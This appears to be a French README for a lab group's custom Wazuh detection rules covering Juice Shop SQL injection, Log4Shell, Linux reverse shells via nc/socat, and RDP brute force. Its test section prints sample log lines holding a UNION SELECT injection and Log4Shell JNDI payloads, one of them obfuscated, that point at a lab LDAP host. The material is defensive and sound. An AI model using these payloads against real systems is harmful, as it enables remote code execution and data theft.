# Règles Wazuh personnalisées

`local_rules.xml` contient les règles ajoutées par le groupe. Les règles d'origine de Wazuh (`/var/ossec/ruleset/rules/`) ne sont jamais modifiées.

| ID | Niveau | Attaque | MITRE | Règles d'origine surchargées |
|---|---|---|---|---|
| 100201 | 10 | Injection SQL dans l'URL (Juice Shop) | T1190 | 31103, 31106, 31164, 31165, 31170, 31171 |
| 100202 | 10 | Juice Shop : défi d'injection SQL résolu | T1190 | aucune |
| 100203 | 12 | Log4Shell dans l'URL d'un log web | T1190 | aucune |
| 100204 | 12 | Log4Shell dans un autre log (ex. Solr) | T1190 | aucune |
| 100205 | 10 | Log4Shell : schéma JNDI substitué (ldap://, rmi://...) | T1190 | aucune |
| 100206 | 12 | Reverse shell Linux : nc/ncat/netcat/socat (auditd) | T1059 | 80792 |
| 100207 | 5 | Échec de connexion RDP | T1110.001 | 60122 |
| 100208 | 10 | Brute force RDP (8 échecs / 120 s) | T1110.001 | 100207 |

## Installer

Sur le manager Wazuh :

```bash
sudo cp local_rules.xml /var/ossec/etc/rules/local_rules.xml
sudo /var/ossec/bin/wazuh-analysisd -t          # aucune ligne ERROR attendue
sudo systemctl restart wazuh-manager
```

## Tester (sans attaque réelle)

```bash
sudo /var/ossec/bin/wazuh-logtest
```

1. Injection SQL : la phase 3 doit afficher `id: '100201'`, `level: '10'`.

   ```
   192.168.22.171 - - [18/Nov/2026:15:00:00 +0100] "GET /rest/products/search?q=a'))%20UNION%20SELECT%201,2--%20 HTTP/1.1" 200 512 "-" "curl/8.5"
   ```

2. Recherche normale : la phase 3 ne doit **pas** afficher 100201 (attendu : 31100, niveau 0).

   ```
   192.168.22.171 - - [18/Nov/2026:15:01:00 +0100] "GET /rest/products/search?q=apple HTTP/1.1" 200 512 "-" "curl/8.5"
   ```

3. Log4Shell dans un log web : la phase 3 doit afficher `id: '100203'` avec l'IP source.

   ```
   192.168.22.171 - - [18/Nov/2026:16:10:00 +0100] "GET /solr/admin/cores?action=%24%7Bjndi:ldap://192.168.22.171:1389/x%7D HTTP/1.1" 200 512 "-" "curl/8.5"
   ```

4. Log4Shell camouflé dans un log applicatif : la phase 3 doit afficher `id: '100204'`. Format imitant un log Solr, à vérifier sur un vrai log.

   ```
   2026-11-18 16:10:00.000 INFO (qtp-1) o.a.s.s.HttpSolrCall path=/admin/cores params={action=${${lower:j}ndi:ldap://192.168.22.171:1389/x}} status=0
   ```

5. Requête Solr normale : ni 100203 ni 100204.

   ```
   192.168.22.171 - - [18/Nov/2026:16:11:00 +0100] "GET /solr/admin/cores?action=STATUS HTTP/1.1" 200 512 "-" "curl/8.5"
   ```

Résultats obtenus le 18/11/2026 sur Wazuh 4.14.10 : les cinq tests passent.

## Limites connues

- Seule l'URL est analysée : l'injection « Login Admin » de Juice Shop (corps POST) n'est pas vue par Wazuh. Elle relève de Security Onion.
- `%27` et `--` peuvent produire des faux positifs sur des URL légitimes. À mesurer pendant l'évaluation.
- Log4Shell : les logs Solr ne contiennent pas l'IP de l'attaquant (100204 sans `srcip`). La connexion sortante LDAP vers l'attaquant relève de Security Onion.
- Groupes incohérents dans Wazuh d'origine : `sql_injection` (31103, 31152) et `sqlinjection` (31164, 31165, 31170, 31171). La règle 100201 les regroupe sous `sql_injection`.
